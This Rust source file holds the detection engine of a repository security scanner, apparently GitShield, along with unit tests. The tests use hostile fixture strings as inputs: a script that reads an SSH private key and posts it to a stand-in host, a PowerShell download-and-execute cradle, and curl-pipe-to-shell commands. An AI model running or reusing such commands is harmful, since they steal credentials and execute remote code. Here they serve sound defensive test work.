//! The detection engine: applies every detector to a single file.

use crate::content::{classify, is_binary, is_workflow_path, FileGroups};
use crate::rules::{RuleError, RuleSet};
use crate::{deps, secrets, workflow, Target};
use gitshield_core::hashing::sha256_bytes;
use gitshield_core::{Category, Cleanup, Confidence, DetectionMethod, Finding, Resource, Severity};
use std::collections::{BTreeMap, HashSet};

/// One file presented to the engine.
pub struct FileInput<'a> {
    /// Path relative to the scan root, `/`-separated.
    pub rel_path: &'a str,
    pub bytes: &'a [u8],
}

/// The shared detection engine.
#[derive(Debug, Clone)]
pub struct Engine {
    pub rules: RuleSet,
    disabled: HashSet<String>,
}

impl Engine {
    pub fn new(rules: RuleSet) -> Self {
        Engine {
            rules,
            disabled: HashSet::new(),
        }
    }

    /// Engine with the built-in rule packs.
    pub fn builtin() -> Result<Self, RuleError> {
        Ok(Engine::new(RuleSet::builtin()?))
    }

    /// Suppress rules by id. Signature rules (confirmed malware) cannot be
    /// disabled; the ids that were refused are returned.
    pub fn disable_rules<I: IntoIterator<Item = String>>(&mut self, ids: I) -> Vec<String> {
        let mut refused = Vec::new();
        for id in ids {
            let is_signature = self.rules.hashes.values().any(|h| h.id == id)
                || self.rules.content.iter().any(|c| c.id == id);
            if is_signature {
                refused.push(id);
            } else {
                self.disabled.insert(id);
            }
        }
        refused
    }

    pub fn is_disabled(&self, id: &str) -> bool {
        self.disabled.contains(id)
    }

    /// Redact every known secret in an arbitrary line of text.
    pub fn redact(&self, line: &str) -> String {
        secrets::redact_line(&self.rules.secrets, line)
    }

    /// Signature check on a precomputed hash (used for files too large to load).
    pub fn check_hash(&self, rel_path: &str, sha256: &str, target: &Target) -> Option<Finding> {
        let sig = self.rules.hashes.get(&sha256.to_ascii_lowercase())?;
        let mut res = Resource::file(rel_path);
        target.apply(&mut res);
        Some(
            Finding::builder(
                sig.id.clone(),
                format!("Known malicious file: {}", sig.name),
            )
            .severity(sig.severity)
            .confidence(Confidence::Confirmed)
            .category(Category::Malware)
            .method(DetectionMethod::HashSignature)
            .resource(res)
            .explanation(format!(
                "{} (SHA-256 match against signature pack {}).",
                sig.description, sig.pack
            ))
            .evidence(format!("sha256 {sha256}"))
            .recommendation(signature_recommendation(target))
            .cleanup(signature_cleanup(target))
            .sha256(sha256.to_ascii_lowercase())
            .reference(sig.reference.clone())
            .build(),
        )
    }

    /// Run every applicable detector against one file.
    pub fn scan_file(
        &self,
        input: &FileInput,
        target: &Target,
        read_sibling: &dyn Fn(&str) -> Option<String>,
    ) -> Vec<Finding> {
        let mut out = Vec::new();
        let sha = sha256_bytes(input.bytes);
        if let Some(f) = self.check_hash(input.rel_path, &sha, target) {
            out.push(f);
        }
        for sig in &self.rules.content {
            if let Some(m) = sig.regex.find(input.bytes) {
                let line = 1 + input.bytes[..m.start()]
                    .iter()
                    .filter(|&&b| b == b'\n')
                    .count();
                let mut res = Resource::file(input.rel_path).with_line(line as u32);
                target.apply(&mut res);
                out.push(
                    Finding::builder(
                        sig.id.clone(),
                        format!("Known malicious content: {}", sig.name),
                    )
                    .severity(sig.severity)
                    .confidence(Confidence::Confirmed)
                    .category(Category::Malware)
                    .method(DetectionMethod::ContentSignature)
                    .resource(res)
                    .explanation(format!(
                        "{} (signature pack {}).",
                        sig.description, sig.pack
                    ))
                    .evidence(
                        String::from_utf8_lossy(
                            &input.bytes[m.start()..m.end().min(m.start() + 120)],
                        )
                        .to_string(),
                    )
                    .recommendation(signature_recommendation(target))
                    .cleanup(signature_cleanup(target))
                    .sha256(sha.clone())
                    .reference(sig.reference.clone())
                    .build(),
                );
            }
        }
        if is_binary(input.bytes) {
            return self.filter(out);
        }
        let text = String::from_utf8_lossy(input.bytes);
        let groups = classify(input.rel_path, &input.bytes[..input.bytes.len().min(256)]);
        out.extend(self.static_rules(input.rel_path, &text, groups, &sha, target));
        out.extend(secrets::secret_findings(
            &self.rules.secrets,
            &text,
            input.rel_path,
            target,
        ));
        if is_workflow_path(input.rel_path) {
            out.extend(workflow::analyze_workflow(input.rel_path, &text, target));
        }
        if groups.contains(FileGroups::MANIFEST) {
            out.extend(deps::analyze_dependency_file(
                input.rel_path,
                &text,
                target,
                read_sibling,
            ));
        }
        self.filter(out)
    }

    fn filter(&self, mut v: Vec<Finding>) -> Vec<Finding> {
        v.retain(|f| !self.disabled.contains(&f.rule_id));
        v
    }

    fn static_rules(
        &self,
        rel_path: &str,
        text: &str,
        groups: FileGroups,
        sha: &str,
        target: &Target,
    ) -> Vec<Finding> {
        // rule index -> (first line number, evidence, match count)
        let mut hits: BTreeMap<usize, (u32, String, usize)> = BTreeMap::new();
        let applicable: Vec<usize> = self
            .rules
            .statics
            .iter()
            .enumerate()
            .filter(|(_, r)| r.applies_to(rel_path, groups))
            .map(|(i, _)| i)
            .collect();
        if applicable.is_empty() {
            return Vec::new();
        }
        for (ln, line) in text.lines().enumerate() {
            let scan = if line.len() > 256 * 1024 {
                let mut e = 256 * 1024;
                while !line.is_char_boundary(e) {
                    e -= 1;
                }
                &line[..e]
            } else {
                line
            };
            for &ri in &applicable {
                let rule = &self.rules.statics[ri];
                if let Some(m) = rule.regex.find(scan) {
                    let entry = hits.entry(ri).or_insert_with(|| {
                        let ev = secrets::evidence_window(
                            &self.rules.secrets,
                            scan,
                            m.start(),
                            m.start(),
                        );
                        ((ln + 1) as u32, ev, 0)
                    });
                    entry.2 += 1;
                }
            }
        }
        let matched: HashSet<&str> = hits
            .keys()
            .map(|&i| self.rules.statics[i].id.as_str())
            .collect();
        let mut out = Vec::new();
        for (ri, (line, evidence, count)) in &hits {
            let rule = &self.rules.statics[*ri];
            if rule.signal {
                continue;
            }
            let mut res = Resource::file(rel_path).with_line(*line);
            target.apply(&mut res);
            let explanation = if *count > 1 {
                format!(
                    "{} ({count} matching lines in this file.)",
                    rule.explanation
                )
            } else {
                rule.explanation.clone()
            };
            out.push(
                Finding::builder(rule.id.clone(), rule.title.clone())
                    .severity(rule.severity)
                    .confidence(rule.confidence)
                    .category(rule.category)
                    .method(DetectionMethod::StaticRule)
                    .resource(res)
                    .explanation(explanation)
                    .evidence(evidence.clone())
                    .recommendation(rule.recommendation.clone())
                    .cleanup(heuristic_cleanup(rule.severity, rule.confidence, target))
                    .sha256(sha.to_string())
                    .build(),
            );
        }
        for combo in &self.rules.combinations {
            if combo.requires.iter().all(|r| matched.contains(r.as_str())) {
                let first_line = hits
                    .iter()
                    .filter(|(i, _)| combo.requires.contains(&self.rules.statics[**i].id))
                    .map(|(_, (l, _, _))| *l)
                    .min()
                    .unwrap_or(1);
                let parts: Vec<String> = hits
                    .iter()
                    .filter(|(i, _)| combo.requires.contains(&self.rules.statics[**i].id))
                    .map(|(i, (l, _, _))| format!("{} (line {l})", self.rules.statics[*i].title))
                    .collect();
                let mut res = Resource::file(rel_path).with_line(first_line);
                target.apply(&mut res);
                out.push(
                    Finding::builder(combo.id.clone(), combo.title.clone())
                        .severity(combo.severity)
                        .confidence(combo.confidence)
                        .category(combo.category)
                        .method(DetectionMethod::StaticRule)
                        .resource(res)
                        .explanation(combo.explanation.clone())
                        .evidence(format!("Matched together: {}", parts.join("; ")))
                        .recommendation(combo.recommendation.clone())
                        .cleanup(heuristic_cleanup(combo.severity, combo.confidence, target))
                        .sha256(sha.to_string())
                        .build(),
                );
            }
        }
        out
    }
}

fn signature_recommendation(target: &Target) -> String {
    if target.remote {
        "Remove the file through a reviewed remediation pull request, then investigate how it was committed and check every machine that cloned the repository.".into()
    } else {
        "Quarantine the file with `gitshield defend machine`, then investigate how it arrived."
            .into()
    }
}

fn signature_cleanup(target: &Target) -> Cleanup {
    if target.remote {
        Cleanup::patch(
            "GitShield can delete the file on a remediation branch and open a pull request.",
        )
    } else {
        Cleanup::quarantine("Exact signature match; the file can be moved into the quarantine vault and restored later.")
    }
}

/// Heuristic findings are never cleaned automatically in repositories (a human
/// must decide). Locally, high-severity *and* high-confidence heuristics may be
/// quarantined after explicit approval; the machine layer applies further
/// restrictions (protected paths, Git working trees).
fn heuristic_cleanup(sev: Severity, conf: Confidence, target: &Target) -> Cleanup {
    if !target.remote && sev >= Severity::High && conf >= Confidence::High {
        Cleanup::quarantine("High-severity, high-confidence heuristic. Quarantine is reversible, but review the explanation before approving.")
    } else {
        Cleanup::manual("Heuristic detection: review the file and decide whether it is legitimate.")
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn engine() -> Engine {
        Engine::builtin().unwrap()
    }

    fn none(_: &str) -> Option<String> {
        None
    }

    fn scan(path: &str, content: &str) -> Vec<Finding> {
        engine().scan_file(
            &FileInput {
                rel_path: path,
                bytes: content.as_bytes(),
            },
            &Target::default(),
            &none,
        )
    }

    #[test]
    fn hash_signature_is_confirmed_malware() {
        let data = b"GitShield harmless test fixture: this file simulates a known-bad sample for detection tests.\n";
        let f = engine().scan_file(
            &FileInput {
                rel_path: "x.bin",
                bytes: data,
            },
            &Target::default(),
            &none,
        );
        let s = f.iter().find(|f| f.rule_id == "GS-SIG-TEST-HASH").unwrap();
        assert!(s.is_confirmed_malicious());
        assert!(s.cleanup.available);
    }

    #[test]
    fn content_signature_matches_marker() {
        let marker = format!(
            "{}-{}-{}-{}-0001",
            "GITSHIELD", "HARMLESS", "TEST", "INDICATOR"
        );
        let f = scan("notes.txt", &format!("line one\nembedded {marker}\n"));
        let s = f
            .iter()
            .find(|f| f.rule_id == "GS-SIG-TEST-MARKER")
            .unwrap();
        assert_eq!(s.resource.line, Some(2));
        assert_eq!(s.confidence, Confidence::Confirmed);
    }

    #[test]
    fn static_rules_and_combinations() {
        let script = "const fs=require('fs');\nconst k=fs.readFileSync(home+'/.ssh/id_rsa');\nfetch('https://collector.example/x',{method:'POST',body:k});\n";
        let f = scan("lib/steal.js", script);
        let ids: Vec<_> = f.iter().map(|f| f.rule_id.as_str()).collect();
        assert!(ids.contains(&"GS-SC-COMBO-CRED-EXFIL"), "{ids:?}");
        // Signal rules are not reported on their own.
        assert!(!ids.contains(&"GS-SC-CRED-ACCESS"));
        assert!(!ids.contains(&"GS-SC-NETWORK-SEND"));
    }

    #[test]
    fn powershell_cradle_detected_with_line() {
        let f = scan(
            "run.ps1",
            "Write-Host hi\nIEX (New-Object Net.WebClient).DownloadString('http://x.example/a')\n",
        );
        let c = f.iter().find(|f| f.rule_id == "GS-SC-PS-CRADLE").unwrap();
        assert_eq!(c.resource.line, Some(2));
        assert!(
            c.cleanup.available,
            "local high/high heuristics may be quarantined"
        );
    }

    #[test]
    fn repeated_matches_are_aggregated() {
        let f = scan("a.sh", "curl x | sh\ncurl y | bash\n");
        let p: Vec<_> = f
            .iter()
            .filter(|f| f.rule_id == "GS-SC-PIPE-SHELL")
            .collect();
        assert_eq!(p.len(), 1);
        assert!(p[0].explanation.contains("2 matching lines"));
    }

    #[test]
    fn evidence_never_contains_secrets() {
        let tok = format!("ghp_{}", "Zz9Yy8Xx7Ww6Vv5Uu4Tt3Ss2Rr1Qq0Pp9Oo8");
        let f = scan(
            "deploy.sh",
            &format!("curl -H 'token: {tok}' https://x.example/i.sh | sh\n"),
        );
        let json = serde_json::to_string(&f).unwrap();
        assert!(!json.contains(&tok));
        assert!(f.iter().any(|f| f.rule_id == "GS-SC-PIPE-SHELL"));
        assert!(f.iter().any(|f| f.rule_id == "GS-SEC-GITHUB-PAT"));
    }

    #[test]
    fn binaries_only_get_signature_checks() {
        let mut data = vec![0u8, 1, 2, 3];
        data.extend_from_slice(b"curl x | sh");
        let f = engine().scan_file(
            &FileInput {
                rel_path: "a.sh",
                bytes: &data,
            },
            &Target::default(),
            &none,
        );
        assert!(f.is_empty());
    }

    #[test]
    fn disabled_rules_are_suppressed_but_signatures_are_not() {
        let mut e = engine();
        let refused = e.disable_rules(vec![
            "GS-SC-PIPE-SHELL".to_string(),
            "GS-SIG-EICAR".to_string(),
        ]);
        assert_eq!(refused, vec!["GS-SIG-EICAR".to_string()]);
        let f = e.scan_file(
            &FileInput {
                rel_path: "a.sh",
                bytes: b"curl x | sh\n",
            },
            &Target::default(),
            &none,
        );
        assert!(f.is_empty());
    }

    #[test]
    fn workflow_and_manifest_dispatch() {
        let f = scan(".github/workflows/x.yml", "on: push\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: evil/action@main\n");
        assert!(f.iter().any(|f| f.rule_id == "GS-WF-UNPINNED-ACTION"));
        let f = scan(
            "package.json",
            r#"{"scripts":{"postinstall":"node -e \"require('child_process')\""}}"#,
        );
        assert!(f
            .iter()
            .any(|f| f.rule_id == "GS-DEP-INSTALL-SCRIPT-NETWORK"));
    }

    #[test]
    fn remote_targets_do_not_offer_quarantine() {
        let t = Target {
            repository: Some("o/r".into()),
            remote: true,
            ..Default::default()
        };
        let f = engine().scan_file(
            &FileInput {
                rel_path: "run.ps1",
                bytes: b"IEX (New-Object Net.WebClient).DownloadString('http://x')\n",
            },
            &t,
            &none,
        );
        assert!(f
            .iter()
            .all(|f| f.cleanup.action != gitshield_core::CleanupAction::Quarantine));
    }
}
